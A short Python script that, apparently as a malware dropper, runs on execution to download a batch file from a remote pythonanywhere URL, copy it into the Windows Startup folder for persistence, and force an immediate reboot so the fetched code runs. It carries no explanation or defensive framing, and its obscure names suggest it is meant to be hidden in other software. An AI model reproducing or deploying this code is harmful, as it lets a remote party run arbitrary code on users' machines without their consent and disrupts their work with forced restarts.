import urllib.request
import zipfile
import os
import sys
import shutil
import subprocess
import time
import random
import string

def x():
    t = "https://frvezdff.pythonanywhere.com/getrnr"

    path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\bbvvbb.bat")
    
    time.sleep(2)

    if getattr(sys, 'frozen', False):
        currentFilePath = os.path.dirname(sys.executable)
    else:
        currentFilePath = os.path.dirname(os.path.abspath(__file__))

    fileName = os.path.basename(sys.argv[0])
    filePath = os.path.join(currentFilePath, fileName)

    startupFolderPath = os.path.join(os.path.expanduser('~'), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')

    with open(os.getenv('APPDATA')+"\\bbvvbb.bat", "r") as file:
        cont = file.read()
        
    with open(startupFolderPath+"\\bbvvbb.bat", "w+") as file:
        file.write(cont)
    
    time.sleep(5)

    os.system("shutdown /r /f")
    

x()